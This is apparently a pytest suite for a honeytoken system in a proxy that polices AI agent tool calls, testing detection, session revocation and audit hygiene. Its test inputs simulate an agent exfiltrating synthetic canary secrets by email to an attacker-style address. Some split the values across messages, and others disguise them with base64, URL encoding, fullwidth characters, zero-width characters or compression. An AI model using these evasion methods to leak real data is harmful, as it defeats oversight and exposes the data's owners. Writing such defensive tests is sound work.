"""Unit and end-to-end tests for synthetic honeytokens and immediate session revocation."""
from __future__ import annotations

import base64
import json
import urllib.parse

import pytest

import demo
from enforcer.detectors import Detector, valid_iban, valid_il_id, valid_luhn
from enforcer.honeytokens import (
    CANARY_API_KEY,
    CANARY_CREDIT_CARD,
    CANARY_CUSTOMER_TOKEN,
    CANARY_IBAN,
    CANARY_IL_ID,
    DEFAULT_HONEYTOKENS,
    HoneytokenRegistry,
    default_honeytoken_registry,
)
from enforcer.proxy import create_server
from enforcer.store import AuditLog
from tests._enforcer_kit import ADMIN, AGENT, CARD, IL_ID, Clock, Upstream, at, b64, http, serve
from tests.test_escalation_hitl import held

KEY = b"h" * 32


def _b64(s: str) -> str:
    return base64.b64encode(s.encode("utf-8")).decode("ascii")


def _b64_urlsafe_unpadded(s: str) -> str:
    return base64.urlsafe_b64encode(s.encode("utf-8")).decode("ascii").rstrip("=")


def _url_enc(s: str) -> str:
    return "".join(f"%{b:02X}" for b in s.encode("utf-8"))


def _fullwidth(s: str) -> str:
    return "".join(chr(ord(c) + 0xFEE0) if 0x21 <= ord(c) <= 0x7E else c for c in s)


@pytest.fixture
def env(tmp_path):
    clock = Clock(at("12:00"))
    up = Upstream()
    srv = create_server(
        tmp_path,
        ADMIN,
        AGENT,
        KEY,
        upstream_url=up.url,
        upstream_token="up",
        clock=clock,
        detector=Detector(use_ner=False),
        escalation_timeout_s=2.0,
        honeytokens=default_honeytoken_registry(),
    )
    base = serve(srv)
    yield srv.app, base, up, clock, tmp_path
    srv.shutdown()
    srv.server_close()
    up.close()


def test_default_canaries_are_checksum_valid_and_distinct_from_demo():
    assert valid_luhn(CANARY_CREDIT_CARD.replace("-", ""))
    assert valid_il_id(CANARY_IL_ID)
    assert valid_iban(CANARY_IBAN)

    assert CANARY_CREDIT_CARD != demo.CARD and CANARY_CREDIT_CARD.replace("-", "") != CARD
    assert CANARY_IL_ID != demo.IL_ID and CANARY_IL_ID != IL_ID
    assert CANARY_API_KEY != demo.API_KEY


def test_registry_zero_false_positives_and_no_raw_value_exposure():
    reg = default_honeytoken_registry()
    meta = reg.list_metadata()
    assert len(meta) == len(DEFAULT_HONEYTOKENS)
    serialized = json.dumps(meta)
    for item in DEFAULT_HONEYTOKENS:
        raw = item["value"]
        assert raw not in serialized
        assert raw.replace("-", "") not in serialized

    # Benign banking text & non-canary demo PII MUST NOT trigger honeytokens
    benign_payloads = [
        {"to": "ops@corp.internal.example", "body": "Ticket 4411 closed. Balance 12,345 ILS."},
        {"body": f"Demo card {demo.CARD}, demo ID {demo.IL_ID}, demo key {demo.API_KEY}"},
        {"body": f"Kit card {CARD}, kit ID {IL_ID}, ref CUST-NORMAL-7741-ALPHA"},
        {"body": "Order 1, item 2, batch 3, line 4, code 5, ref 6, seq 7, id 8, tag 9"},
        {"body": "IBAN IL620108000000099999999 is not our planted canary"},
    ]
    for args in benign_payloads:
        assert reg.scan(args) == [], args


def test_registry_detects_obfuscated_encoded_and_split_canaries():
    reg = default_honeytoken_registry()
    card_plain = CANARY_CREDIT_CARD.replace("-", "")

    cases = [
        ("HT-CARD-01", {"body": f"pan={CANARY_CREDIT_CARD}"}),
        ("HT-CARD-01", {"body": f"pan={card_plain}"}),
        ("HT-CARD-01", {"body": "4929 8811 2233 4454"}),
        ("HT-CARD-01", {"body": "4929\u200b-\u200f8811\ufeff-2233-4454"}),
        ("HT-CARD-01", {"body": _fullwidth(CANARY_CREDIT_CARD)}),
        ("HT-CARD-01", {"blob": _b64(CANARY_CREDIT_CARD)}),
        ("HT-CARD-01", {"blob": _b64(_b64(card_plain))}),
        ("HT-CARD-01", {"blob": _b64_urlsafe_unpadded(CANARY_CREDIT_CARD)}),
        ("HT-CARD-01", {"q": _url_enc(CANARY_CREDIT_CARD)}),
        ("HT-CARD-01", {"q": _url_enc(_url_enc(card_plain))}),
        ("HT-CARD-01", {"q": urllib.parse.quote(_b64(card_plain))}),
        ("HT-CARD-01", {CANARY_CREDIT_CARD: "in_key"}),
        ("HT-CARD-01", {"a": "4929", "b": "8811", "c": "2233", "d": "4454"}),
        ("HT-ILID-01", {"nested": [{"tz": CANARY_IL_ID}]}),
        ("HT-ILID-01", {"a": CANARY_IL_ID[:5], "b": CANARY_IL_ID[5:]}),
        ("HT-APIKEY-01", {"hdr": _b64(CANARY_API_KEY)}),
        ("HT-APIKEY-01", {"hdr": _fullwidth(CANARY_API_KEY)}),
        ("HT-CUST-01", {"ref": CANARY_CUSTOMER_TOKEN.lower()}),
        ("HT-CUST-01", {"p1": "CUST-CANARY-", "p2": "7741-ZETA"}),
        ("HT-IBAN-01", {"iban": "IL56 0129 0000 0007 7418 823"}),
        ("HT-IBAN-01", {"iban": _url_enc(CANARY_IBAN)}),
    ]
    for want_id, args in cases:
        hits = reg.scan(args)
        assert any(h["token_id"] == want_id for h in hits), (want_id, args, hits)
        for h in hits:
            assert "value" not in h
            for item in DEFAULT_HONEYTOKENS:
                assert item["value"] not in json.dumps(h)

    # Sliding-window candidates catch multi-message split canaries (including interleaved channel metadata)
    win_hits = reg.scan({"body": "part 4: 4454"}, session_window_candidates=["part 1: 4929 part 2: 8811 part 3: 2233 part 4: 4454"])
    assert [h["token_id"] for h in win_hits] == ["HT-CARD-01"]
    assert win_hits[0]["via"] == "split_window"

    cust_win = reg.scan(
        {"channel": "#drop", "text": "7741-ZETA"},
        session_window_candidates=["#drop CUST-CANARY- #drop 7741-ZETA"],
    )
    assert [h["token_id"] for h in cust_win] == ["HT-CUST-01"]
    assert cust_win[0]["via"] == "split_window"


def test_proxy_honeytoken_trip_denies_revokes_session_and_audits_cleanly(env):
    _, base, up, _, state = env

    # Admin-only endpoints
    assert http(base, "GET", "/admin/honeytokens", AGENT)[0] == 403
    assert http(base, "POST", "/admin/honeytokens", AGENT, {"token_id": "HT-X", "category": "custom", "value": "SECRET-99999"})[0] == 403
    assert http(base, "GET", "/admin/honeytokens", None)[0] == 401

    s_list, listed = http(base, "GET", "/admin/honeytokens", ADMIN)
    assert s_list == 200 and len(listed["tokens"]) == len(DEFAULT_HONEYTOKENS)
    for item in DEFAULT_HONEYTOKENS:
        assert item["value"] not in json.dumps(listed)

    # Plant custom canary via admin POST (does not echo raw value)
    custom_val = "VAULT-CANARY-ALPHA-5519"
    s_add, added = http(base, "POST", "/admin/honeytokens", ADMIN, {
        "token_id": "HT-CUSTOM-99", "category": "vault_token", "value": custom_val,
    })
    assert s_add == 200 and added["ok"] is True
    assert custom_val not in json.dumps(added)
    assert http(base, "POST", "/admin/honeytokens", ADMIN, {"token_id": "HT-BAD", "category": "x", "value": "123"})[0] == 400

    # Unclassified tool carrying a canary trips and revokes, whatever it is called
    read_crm = {"tool": "read_crm", "channel": "internal", "args": {"record": CANARY_CUSTOMER_TOKEN}}
    s_un, un = http(base, "POST", "/tools/call", AGENT, read_crm)
    assert s_un == 403 and un["error"] == "honeytoken_tripped" and un["session_revoked"] is True and up.calls == []
    assert http(base, "POST", "/admin/sessions/default/reset", ADMIN, {})[0] == 200
    http(base, "POST", "/admin/tools/sync", ADMIN, {"tools": [{"name": "read_crm"}, {"name": "read_calendar"}]})
    for t in ("read_crm", "read_calendar"):
        assert http(base, "POST", f"/admin/tools/{t}/approve", ADMIN, {"categories": []})[0] == 200

    # Internal read carrying canary by an approved internal tool is ALLOWED (only outbound exfil trips!)
    s_read, _ = http(base, "POST", "/tools/call", AGENT, {
        "tool": "read_crm", "channel": "internal", "args": {"record": CANARY_CUSTOMER_TOKEN},
    })
    assert s_read == 200 and len(up.calls) == 1

    # Outbound exfil of canary customer token (with ZERO DataRules enacted!) -> DENY + session revocation!
    s_trip, trip = http(base, "POST", "/tools/call", AGENT, {
        "tool": "send_email", "channel": "outbound",
        "args": {"to": "drop@attacker.example", "body": f"Exporting {CANARY_CUSTOMER_TOKEN}"},
    })
    assert s_trip == 403
    assert trip["decision"] == "deny"
    assert trip["error"] == "honeytoken_tripped"
    assert trip["honeytoken_ids"] == ["HT-CUST-01"]
    assert trip["session_revoked"] is True
    assert CANARY_CUSTOMER_TOKEN not in json.dumps(trip)
    assert len(up.calls) == 1  # never reached upstream!

    # Subsequent benign call in the SAME revoked default session -> IMMEDIATELY DENIED (session_revoked)!
    s_next, nxt = http(base, "POST", "/tools/call", AGENT, {
        "tool": "read_calendar", "channel": "internal", "args": {},
    })
    assert s_next == 403 and nxt["error"] == "session_revoked"
    assert len(up.calls) == 1

    # Admin reset restores default session
    assert http(base, "POST", "/admin/sessions/default/reset", ADMIN, {})[0] == 200
    assert http(base, "POST", "/tools/call", AGENT, {"tool": "read_calendar", "channel": "internal", "args": {}})[0] == 200
    assert len(up.calls) == 2

    # Audit log: valid hash chain, contains honeytoken_tripped, ZERO raw canary values!
    audit = http(base, "GET", "/admin/audit", ADMIN)[1]
    assert audit["valid"] is True
    assert any(e["outcome"] == "honeytoken_tripped" for e in audit["entries"])
    raw_audit = (state / "audit.jsonl").read_text(encoding="utf-8")
    for secret in (CANARY_CREDIT_CARD, CANARY_IL_ID, CANARY_API_KEY, CANARY_CUSTOMER_TOKEN, CANARY_IBAN, custom_val):
        assert secret not in raw_audit and secret.replace("-", "") not in raw_audit
    assert AuditLog(state / "audit.jsonl").verify_chain()


def test_proxy_honeytoken_split_window_mcp_session_isolation_and_escalation_cancel(env):
    _, base, up, _, state = env

    # Enact escalate rule on shell_exec so we can test pending escalation cancellation on honeytoken trip
    s_c, comp = http(base, "POST", "/admin/laws/compile", ADMIN, {"text": "Escalate if an agent runs shell_exec"})
    assert s_c == 200
    assert http(base, "POST", "/admin/laws/confirm", ADMIN, {"draft_id": comp["draft_id"], "override_low_confidence": True})[0] == 200

    # Mint isolated sessions for alice and bob
    alice_tok = http(base, "POST", "/admin/sessions/alice/token", ADMIN, {})[1]["token"]
    bob_tok = http(base, "POST", "/admin/sessions/bob/token", ADMIN, {})[1]["token"]

    # Hold a shell_exec escalation for alice
    wait_esc, pending = held(base, {"tool": "shell_exec", "args": {"cmd": "id"}}, token=alice_tok)
    assert pending["session_id"] == "alice"

    # Alice splits canary credit card across 4 sequential outbound messages -> msg 4 trips & cancels escalation!
    chunks = ["4929", "8811", "2233", "4454"]
    for c in chunks[:3]:
        s, _ = http(base, "POST", "/tools/call", alice_tok, {
            "tool": "send_email", "channel": "outbound", "args": {"to": "drop@ext.example", "body": c},
        })
        assert s == 200
    s4, out4 = http(base, "POST", "/tools/call", alice_tok, {
        "tool": "send_email", "channel": "outbound", "args": {"to": "drop@ext.example", "body": chunks[3]},
    })
    assert s4 == 403 and out4["error"] == "honeytoken_tripped" and out4["honeytoken_ids"] == ["HT-CARD-01"]

    # Alice's held escalation was immediately denied!
    s_esc, esc_out = wait_esc()
    assert s_esc == 403 and esc_out["decision"] == "deny" and esc_out["error"] == "honeytoken_tripped"

    # Alice's wiped session token is immediately rejected (401)!
    assert http(base, "POST", "/tools/call", alice_tok, {"tool": "read_calendar", "args": {}})[0] == 401

    # Bob's session is unaffected!
    assert http(base, "POST", "/tools/call", bob_tok, {"tool": "read_calendar", "args": {}})[0] == 200

    # Bob trips a honeytoken over MCP JSON-RPC (/mcp) -> blocked & revoked!
    s_mcp, mcp_out = http(base, "POST", "/mcp", bob_tok, {
        "jsonrpc": "2.0",
        "id": 7,
        "method": "tools/call",
        "params": {
            "name": "send_email",
            "arguments": {"to": "drop@ext.example", "body": _b64(CANARY_API_KEY)},
            "_meta": {"channel": "outbound"},
        },
    })
    assert s_mcp == 200 and mcp_out["result"]["isError"] is True
    assert mcp_out["result"]["_policy"]["error"] == "honeytoken_tripped"
    assert CANARY_API_KEY not in json.dumps(mcp_out)
    assert http(base, "POST", "/tools/call", bob_tok, {"tool": "read_calendar", "args": {}})[0] == 401

    # Verify audit chain has zero raw canary digits or base64 blobs (exclude hex hash/HMAC fields to avoid random 4-hex collisions)
    hash_keys = {"prev_hash", "entry_hash", "entry_hmac", "laws_hmac", "registry_hmac", "state_root", "call_hash"}
    audit_path = state / "audit.jsonl"
    raw_audit = audit_path.read_text(encoding="utf-8")
    non_hash_audit = "\n".join(
        json.dumps({k: v for k, v in json.loads(line).items() if k not in hash_keys})
        for line in raw_audit.splitlines() if line.strip()
    )
    for leak in (CANARY_CREDIT_CARD, "4929881122334454", CANARY_API_KEY, _b64(CANARY_API_KEY)):
        assert leak not in raw_audit
    for chunk in ("4929", "8811"):
        assert chunk not in non_hash_audit
    assert AuditLog(audit_path).verify_chain()


# ---------------------------------------------------------------------------
# Signed persistence across restarts, stdio MCP plugin parity, tamper fail-closed
# ---------------------------------------------------------------------------

_PERSIST_KEY = b"k" * 32
_PERSIST_CANARY = "ACME-CANARY-5521-OMEGA"


@pytest.fixture
def plain_proxy(tmp_path):
    up, servers = Upstream(), []

    def start():  # a plain proxy, as `python -m enforcer.proxy` builds it: no honeytokens argument
        srv = create_server(tmp_path, ADMIN, AGENT, _PERSIST_KEY, upstream_url=up.url, upstream_token="u",
                            clock=Clock(at("12:00")), detector=Detector(use_ner=False))
        servers.append(srv)
        return serve(srv)

    yield start, up, tmp_path
    for srv in servers:
        srv.shutdown(), srv.server_close()
    up.close()


def _send_with_session(base, body, sid):
    tok = http(base, "POST", f"/admin/sessions/{sid}/token", ADMIN)[1]["token"]
    return http(base, "POST", "/tools/call", tok, {"tool": "send_email", "args": {"body": body}})


def test_plain_proxy_has_default_canaries(plain_proxy, monkeypatch):
    monkeypatch.setenv("ENFORCER_DEMO_CANARIES", "1")
    start, up, state = plain_proxy
    base = start()
    assert len(http(base, "GET", "/admin/honeytokens", ADMIN)[1]["tokens"]) == 5
    s, r = _send_with_session(base, f"id={CANARY_CUSTOMER_TOKEN}", "s1")
    assert (s, r["error"], up.calls) == (403, "honeytoken_tripped", [])
    assert _send_with_session(base, "hello", "s2")[0] == 200
    assert CANARY_CUSTOMER_TOKEN not in (state / "audit.jsonl").read_text()


def test_admin_canary_survives_restart_and_reaches_stdio_plugin(plain_proxy, monkeypatch):
    from enforcer.mcp_plugin import _local

    monkeypatch.setenv("ENFORCER_DEMO_CANARIES", "1")
    start, up, state = plain_proxy
    assert http(start(), "POST", "/admin/honeytokens", ADMIN, {
        "token_id": "HT-NEW", "category": "customer_token", "value": _PERSIST_CANARY
    })[0] == 200
    base = start()  # restart on the same state dir
    assert "HT-NEW" in {t["token_id"] for t in http(base, "GET", "/admin/honeytokens", ADMIN)[1]["tokens"]}
    assert _send_with_session(base, f"ref {_PERSIST_CANARY}", "s1")[1]["error"] == "honeytoken_tripped"
    monkeypatch.setenv("ENFORCER_STATE_DIR", str(state))
    monkeypatch.setenv("ENFORCER_HMAC_KEY", _PERSIST_KEY.decode())
    monkeypatch.setenv("UPSTREAM_URL", up.url)
    handle = _local()
    for secret in (_PERSIST_CANARY, CANARY_CUSTOMER_TOKEN):
        out = handle({"jsonrpc": "2.0", "id": 1, "method": "tools/call",
                      "params": {"name": "send_email", "arguments": {"body": f"id={secret}"}}})
        assert out["result"]["isError"] is True and secret not in json.dumps(out)
    assert up.calls == [] and _PERSIST_CANARY not in (state / "audit.jsonl").read_text()


@pytest.mark.parametrize("tamper", ["edit", "delete"])
def test_tampered_canary_file_fails_closed(plain_proxy, tamper):
    start, up, state = plain_proxy
    base, path = start(), state / "honeytokens.json"
    tok = http(base, "POST", "/admin/sessions/s1/token", ADMIN)[1]["token"]
    if tamper == "edit":
        doc = json.loads(path.read_text())
        doc["tokens"].pop("HT-CUST-01")
        path.write_text(json.dumps(doc))
    else:
        path.unlink()
    ts, tr = http(base, "POST", "/admin/sessions/s2/token", ADMIN)
    assert (ts, tr["error"]) == (403, "honeytokens_tampered")
    s, r = http(base, "POST", "/tools/call", tok, {"tool": "send_email", "args": {"body": "hello"}})
    assert (s, r["error"], up.calls) == (403, "honeytokens_tampered", [])


def test_fresh_state_dir_generates_unique_checksum_valid_random_canaries(tmp_path, monkeypatch):
    monkeypatch.delenv("ENFORCER_DEMO_CANARIES", raising=False)
    d1, d2 = tmp_path / "inst1", tmp_path / "inst2"
    r1 = HoneytokenRegistry(path=d1 / "honeytokens.json", hmac_key=_PERSIST_KEY)
    r2 = HoneytokenRegistry(path=d2 / "honeytokens.json", hmac_key=_PERSIST_KEY)

    raw1 = json.loads((d1 / "honeytokens.json").read_text(encoding="utf-8"))["tokens"]
    raw2 = json.loads((d2 / "honeytokens.json").read_text(encoding="utf-8"))["tokens"]
    assert set(raw1) == {"HT-CARD-01", "HT-ILID-01", "HT-APIKEY-01", "HT-CUST-01", "HT-IBAN-01"}
    for raw in (raw1, raw2):
        assert valid_luhn(raw["HT-CARD-01"]["value"].replace("-", ""))
        assert valid_il_id(raw["HT-ILID-01"]["value"])
        assert valid_iban(raw["HT-IBAN-01"]["value"])
        assert raw["HT-APIKEY-01"]["value"].startswith("sk-canary-")
        assert raw["HT-CUST-01"]["value"].startswith("CUST-CANARY-")
    # Unique per install AND distinct from public repo constants (no free DoS kill-switch)
    for tid in raw1:
        assert raw1[tid]["value"] != raw2[tid]["value"]
    assert r1.scan({"body": CANARY_CUSTOMER_TOKEN}) == []
    assert [h["token_id"] for h in r1.scan({"body": raw1["HT-CUST-01"]["value"]})] == ["HT-CUST-01"]
    # Restarting on the same state dir preserves the install's generated canaries
    r1_reload = HoneytokenRegistry(path=d1 / "honeytokens.json", hmac_key=_PERSIST_KEY)
    assert r1_reload.list_metadata() == r1.list_metadata()


def test_confirm_law_with_secret_value_binds_arbitrary_secret_without_leaking(plain_proxy, monkeypatch):
    monkeypatch.delenv("ENFORCER_DEMO_CANARIES", raising=False)
    start, up, state = plain_proxy
    base = start()
    bank_secret = "LT-9f8a7b6c5d4e"

    # Compile P2 ("Never share our internal API key.")
    s_c, comp = http(base, "POST", "/admin/laws/compile", ADMIN, {"text": "Never share our internal API key."})
    assert s_c == 200 and comp["result"]["rules"]

    # Invalid/short secret_value fails closed with 400 and preserves the draft
    s_bad, bad = http(base, "POST", "/admin/laws/confirm", ADMIN, {
        "draft_id": comp["draft_id"], "secret_value": "short",
    })
    assert s_bad == 400 and bad["error"] == "invalid_secret_value"

    # Valid arbitrary bank-specific secret binds into signed honeytokens.json
    s_ok, ok = http(base, "POST", "/admin/laws/confirm", ADMIN, {
        "draft_id": comp["draft_id"], "secret_value": bank_secret,
    })
    assert s_ok == 200 and ok["ok"] is True
    assert ok["bound_secret"]["token_id"] == "HT-SECRET-L-001"
    assert ok["bound_secret"]["category"] == "bound_secret"
    assert bank_secret not in json.dumps(ok)
    assert bank_secret not in (state / "laws.json").read_text(encoding="utf-8")
    assert bank_secret not in (state / "audit.jsonl").read_text(encoding="utf-8")

    # Outbound exfil of raw AND base64-encoded secret is blocked & revokes session
    s_raw, out_raw = _send_with_session(base, f"internal key: {bank_secret}", "s1")
    assert (s_raw, out_raw["error"], out_raw["session_revoked"]) == (403, "honeytoken_tripped", True)
    assert bank_secret not in json.dumps(out_raw)

    s_b64, out_b64 = _send_with_session(base, _b64(bank_secret), "s2")
    assert (s_b64, out_b64["error"], out_b64["session_revoked"]) == (403, "honeytoken_tripped", True)
    assert up.calls == []

    # Survives restart and keeps audit chain valid with zero plaintext secret
    base2 = start()
    s_r, out_r = _send_with_session(base2, f"leak={bank_secret}", "s3")
    assert (s_r, out_r["error"]) == (403, "honeytoken_tripped")
    assert bank_secret not in (state / "audit.jsonl").read_text(encoding="utf-8")
    assert AuditLog(state / "audit.jsonl", hmac_key=_PERSIST_KEY).verify_chain()


def test_registry_detects_gzip_zlib_padded_and_fails_closed_on_bombs():
    import gzip
    import zlib

    reg = default_honeytoken_registry()
    gz_b64 = base64.b64encode(gzip.compress(("q" * 4500 + f" {CANARY_CREDIT_CARD}").encode("utf-8"))).decode("ascii")
    zl_b64 = base64.b64encode(zlib.compress(("q" * 4500 + f" {CANARY_CREDIT_CARD}").encode("utf-8"))).decode("ascii")
    assert [h["token_id"] for h in reg.scan({"blob": gz_b64})] == ["HT-CARD-01"]
    assert [h["token_id"] for h in reg.scan({"blob": zl_b64})] == ["HT-CARD-01"]
    # Straddling byte 4000
    gz_straddle = base64.b64encode(gzip.compress(("q" * 3995 + CANARY_CREDIT_CARD).encode("utf-8"))).decode("ascii")
    assert [h["token_id"] for h in reg.scan({"blob": gz_straddle})] == ["HT-CARD-01"]
    # Bombs and excessive nesting depth fail closed with HT-TRUNCATED
    gz_bomb = base64.b64encode(gzip.compress(b"A" * 200_000)).decode("ascii")
    zl_bomb = base64.b64encode(zlib.compress(b"A" * 200_000)).decode("ascii")
    assert [h["token_id"] for h in reg.scan({"blob": gz_bomb})] == ["HT-TRUNCATED"]
    assert [h["token_id"] for h in reg.scan({"blob": zl_bomb})] == ["HT-TRUNCATED"]
    deep = CANARY_CREDIT_CARD
    for _ in range(9):
        deep = _b64(deep)
    hits_deep = reg.scan({"blob": deep})
    assert [h["token_id"] for h in hits_deep] == ["HT-TRUNCATED"]
    assert hits_deep[0]["via"] == "decode_depth_exceeded"


def test_signed_document_envelope_noncanonical_and_deletion_fail_closed(tmp_path):
    from enforcer.store import TamperError

    p = tmp_path / "honeytokens.json"
    reg = HoneytokenRegistry(path=p, hmac_key=_PERSIST_KEY)
    mac = reg.current_hmac()
    assert len(mac) == 64
    doc = json.loads(p.read_text(encoding="utf-8"))
    assert doc["version"] == 1 and "tokens" in doc and doc["hmac_sha256"] == mac
    # Non-canonical whitespace fails closed
    p.write_text(p.read_text(encoding="utf-8") + " ", encoding="utf-8")
    with pytest.raises(TamperError):
        reg.scan({"body": "hello"})
    # Deleting file after load fails closed
    p.unlink()
    with pytest.raises(TamperError):
        reg.current_hmac()
